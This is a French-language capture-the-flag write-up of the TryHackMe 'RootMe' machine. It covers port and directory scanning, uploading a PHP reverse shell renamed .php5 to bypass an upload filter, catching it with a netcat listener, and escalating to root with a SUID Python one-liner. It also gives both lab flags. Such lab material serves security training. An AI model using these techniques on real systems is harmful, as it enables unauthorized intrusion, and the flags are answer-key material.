# RootMe — Writeup (TryHackMe)
<img width="700" height="700" alt="image" src="https://github.com/user-attachments/assets/5807f60a-098e-4c85-809d-b7619f5a6787" />


Documentation pas à pas de la résolution de la machine **RootMe** sur **TryHackMe**.

## Informations générales

- **Cible** : `10.130.157.169`
- **OS** : Ubuntu Linux (`Apache/2.4.41`, `OpenSSH 8.2p1`)
- **Flag utilisateur (`user.txt`)** : `THM{y0u_g0t_a_sh3ll}`
- **Flag root (`root.txt`)** : `THM{pr1v1l3g3_3sc4l4t10n}`

---

## 1. Reconnaissance — Scan Nmap

On commence par un scan complet des ports TCP avec détection des versions et scripts par défaut :

```bash
sudo nmap -T4 -sV -p- -sC 10.130.157.169
```

Ports ouverts découverts :
- **`22/tcp`** : `ssh` — `OpenSSH 8.2p1 Ubuntu 4ubuntu0.13`
- **`80/tcp`** : `http` — `Apache httpd 2.4.41 (Ubuntu)` (titre : `HackIT - Home`)

![Scan Nmap complet sur 10.130.157.169](Capture%20d%27%C3%A9cran%202026-11-30%20032206.png)

---

## 2. Énumération web — Gobuster

On lance une énumération de répertoires avec `gobuster` et la wordlist `common.txt` :

```bash
gobuster dir -u http://10.130.157.169 -w /usr/share/wordlists/dirb/common.txt
```

Répertoires intéressants identifiés :
- `/panel/` (`Status: 301`)
- `/uploads/` (`Status: 301`)
- `/index.php` (`Status: 200`)

![Énumération des répertoires web avec Gobuster](Capture%20d%27%C3%A9cran%202026-11-30%20033201.png)

---

## 3. Exploitation — Upload d'un Reverse Shell PHP5

En visitant `http://10.130.157.169/panel/`, on trouve un formulaire d'upload de fichiers (*« Select a file to upload: »*).

![Interface d'upload sur /panel/](Capture%20d%27%C3%A9cran%202026-11-30%20033319.png)

On génère un reverse shell PHP et on l'enregistre avec l'extension `.php5` (`reverseShell.php5`) afin de contourner la restriction sur `.php`. L'upload sur `/panel/` réussit avec le message *« O arquivo foi upado com sucesso! »*.

![Confirmation de l'upload du fichier sur /panel/](Capture%20d%27%C3%A9cran%202026-11-30%20034516.png)

Le fichier apparaît bien dans le répertoire `http://10.130.157.169/uploads/` :

![Listing du répertoire /uploads/ contenant reverseShell.php5](Capture%20d%27%C3%A9cran%202026-11-30%20034534.png)

---

## 4. Obtention du shell et flag utilisateur (`user.txt`)

On démarre un listener Netcat sur le port `1234` avant de déclencher `reverseShell.php5` depuis `/uploads/` :

```bash
nc -nlvp 1234
```

On obtient un shell en tant que `www-data` :

![Connexion reverse shell reçue via Netcat en tant que www-data](Capture%20d%27%C3%A9cran%202026-11-30%20034558.png)

On recherche puis on lit le flag utilisateur :

```bash
find / -name user.txt 2>/dev/null
cat /var/www/user.txt
```

Résultat : `THM{y0u_g0t_a_sh3ll}`

![Recherche et lecture de /var/www/user.txt](Capture%20d%27%C3%A9cran%202026-11-30%20035801.png)

---

## 5. Élévation de privilèges — SUID Python

On recherche les binaires possédant le bit SUID appartenant à `root` :

```bash
find / -user root -perm -4000 2>/dev/null
```

Parmi les résultats, on repère **`/usr/bin/python2.7`** :

![Recherche des binaires SUID montrant /usr/bin/python2.7](Capture%20d%27%C3%A9cran%202026-11-30%20040232.png)

En consultant **GTFOBins** (`gtfobins.org/gtfobins/python/#suid`), on vérifie la commande d'exploitation adaptée au contexte SUID (utilisation de l'argument `-p` avec `/bin/sh` pour conserver les privilèges effectifs).

![Page GTFOBins pour Python SUID](Capture%20d%27%C3%A9cran%202026-11-30%20040628.png)

On exécute la commande sur la machine cible pour passer `root`, puis on récupère le dernier flag :

```bash
/usr/bin/python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
whoami
find / -name root.txt 2>/dev/null
cat /root/root.txt
```

Résultat : `THM{pr1v1l3g3_3sc4l4t10n}`

![Élévation de privilèges root via Python SUID et lecture de /root/root.txt](Capture%20d%27%C3%A9cran%202026-11-30%20041547.png)
